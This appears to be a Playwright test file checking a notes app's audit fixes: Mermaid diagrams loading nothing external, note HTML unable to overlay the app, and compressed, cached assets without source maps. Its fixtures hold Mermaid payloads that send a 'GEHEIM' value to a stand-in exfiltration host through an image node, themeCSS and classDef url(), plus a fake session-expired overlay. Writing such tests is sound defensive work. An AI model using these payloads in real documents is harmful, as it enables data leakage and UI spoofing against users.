import { expect, test, type Browser, type Page, type Request } from "./pw";
import seed from "../dev/seed.example.json" with { type: "json" };

/**
 * 2.24, fixes of the web audit (docs/plans/2026-11-06-pruefung/runde1-web.md): Mermaid diagrams load nothing from
 * elsewhere (W1-02: image node, themeCSS in %%{init}%%, url() in style lines), a note cannot lay an app layer over the
 * app (W1-03: class="modal-backdrop"), the client comes compressed with long-cached assets and without source maps
 * (W1-05/W1-08). Uses the shared admin; its vault is deleted at the end.
 */

const admin = seed.admin;
test.describe.configure({ mode: "serial" });

const CSRF = { "X-Requested-With": "vault" };
let page: Page;
let vault = "";
const outside: string[] = [];

const api = {
  post: async (url: string, data: unknown = {}) => (await page.request.post(`/api/v1${url}`, { headers: CSRF, data })).json(),
  del: (url: string) => page.request.delete(`/api/v1${url}`, { headers: CSRF }),
};

async function login(browser: Browser) {
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 800 }, locale: "de-DE" });
  const p = await ctx.newPage();
  const info = await (await p.request.get("/api/v1/info")).json();
  if (info.setupRequired) await p.request.post("/api/v1/setup", { headers: CSRF, data: { username: admin.username, password: admin.password, displayName: admin.displayName } });
  await p.goto("/");
  const home = p.getByRole("heading", { name: /^(Meine Vaults|My vaults)$/ }).or(p.getByRole("tree"));
  const user = p.getByLabel(/^(Benutzername|Username)$/);
  await expect(home.or(user).first()).toBeVisible();
  if (await user.isVisible()) {
    await user.fill(admin.username);
    await p.getByLabel(/^(Passwort|Password)$/).fill(admin.password);
    await p.getByRole("button", { name: /^(Anmelden|Sign in)$/ }).click();
  }
  await expect(home).toBeVisible();
  return p;
}

async function openReading(file: string) {
  await page.goto(`/#/vault/${vault}/${encodeURIComponent(file)}`);
  await expect(page.locator(".cm-content").or(page.locator(".reading-view"))).toBeVisible();
  if (!(await page.locator(".reading-view").isVisible())) await page.getByRole("button", { name: /^Leseansicht/ }).first().click();
  await expect(page.locator(".reading-view")).toBeVisible();
}

const MERMAID = [
  "# Diagramme",
  "",
  "```mermaid",
  "flowchart TD",
  "  A[Start] --> C",
  '  C@{ img: "https://audit8-exfil.invalid/mermaid-img.png?d=GEHEIM", label: "Bild", pos: "t", h: 60, constraint: "on" }',
  "```",
  "",
  "```mermaid",
  '%%{init: {"themeCSS": ".node rect{fill:url(https://audit8-exfil.invalid/mermaid-css?d=GEHEIM)}"}}%%',
  "graph TD",
  "  X[Eins] --> Y[Zwei]",
  "```",
  "",
  "```mermaid",
  "graph TD",
  "  P[Drei] --> Q[Vier]",
  "  classDef boese fill:#f96,background:url(//audit8-exfil.invalid/mermaid-classdef)",
  "  class P boese",
  "```",
  "",
].join("\n");

test.beforeAll(async ({ browser }) => {
  page = await login(browser);
  page.on("request", (r: Request) => r.url().includes("audit8-exfil") && outside.push(r.url()));
  await page.route(/audit8-exfil/, (r) => r.abort());
  vault = (await api.post("/vaults", { name: "Web-Prüfung 2.24" })).vault.id;
  await api.post(`/vaults/${vault}/files`, { path: "Diagramme.md", type: "file", content: MERMAID });
  await api.post(`/vaults/${vault}/files`, { path: "Schicht.md", type: "file", content: '<div class="modal-backdrop">Sitzung abgelaufen</div>\n\n<div class="user-hinweis">Eigene Klasse</div>\n\n> [!note] Callout\n> bleibt\n' });
});

test.afterAll(async () => {
  if (vault) await api.del(`/vaults/${vault}`);
  await page.context().close();
});

test("W1-02: Mermaid diagrams draw but load nothing from elsewhere (reading view and live preview)", async () => {
  await openReading("Diagramme.md");
  const rv = page.locator(".reading-view");
  await expect(rv.locator(".mermaid-diagram:not([data-mermaid-pending])")).toHaveCount(3, { timeout: 20_000 });
  // The image node becomes a plain box with its label; the init directive's CSS is ignored.
  await expect(rv.locator(".mermaid-diagram").nth(0).locator("svg")).toContainText("Bild");
  await expect(rv.locator(".mermaid-diagram").nth(1).locator("svg")).toContainText("Eins");
  await expect(rv.locator(".mermaid-diagram image, .mermaid-diagram img")).toHaveCount(0);
  const html = await rv.evaluate((el) => el.innerHTML);
  expect(html).not.toMatch(/(?<!x-)url\(\s*(?:"|&quot;|')?\s*https?:/i);
  // Live preview uses the same renderer.
  await page.getByRole("button", { name: /^(Bearbeiten|Edit)/ }).first().click();
  await expect(page.locator(".cm-content .cm-mermaid-block svg").first()).toBeVisible({ timeout: 20_000 });
  await page.waitForTimeout(500);
  expect(outside).toEqual([]);
});

test("W1-03: a note's class cannot cover the app; callouts and own user- classes stay", async () => {
  await openReading("Schicht.md");
  const rv = page.locator(".reading-view");
  await expect(rv).toContainText("Sitzung abgelaufen");
  await expect(page.locator(".reading-view .modal-backdrop")).toHaveCount(0);
  await expect(rv.locator(".user-hinweis")).toHaveText("Eigene Klasse");
  await expect(rv.locator(".callout")).toBeVisible();
  // The file tree still takes clicks.
  const row = page.locator('.tree-item[data-path="Diagramme.md"]');
  const box = (await row.boundingBox())!;
  const hit = await page.evaluate(([x, y]) => document.elementFromPoint(x, y)?.closest(".tree-item")?.getAttribute("data-path") ?? null, [box.x + box.width / 2, box.y + box.height / 2]);
  expect(hit).toBe("Diagramme.md");
});

test("W1-05/W1-08: assets come compressed and long-cached, index.html is checked, no source maps", async () => {
  const index = await page.request.get("/", { headers: { "Accept-Encoding": "br, gzip" } });
  expect(index.headers()["cache-control"]).toBe("no-cache");
  const js = (await index.text()).match(/src="\.\/(assets\/index-[^"]+\.js)"/)?.[1];
  expect(js).toBeTruthy();
  const asset = await page.request.get(`/${js}`, { headers: { "Accept-Encoding": "br, gzip" } });
  expect(asset.status()).toBe(200);
  expect(asset.headers()["content-encoding"]).toBe("br");
  expect(asset.headers()["cache-control"]).toBe("public, max-age=31536000, immutable");
  expect((await page.request.get(`/${js}.map`)).status()).toBe(404);
});
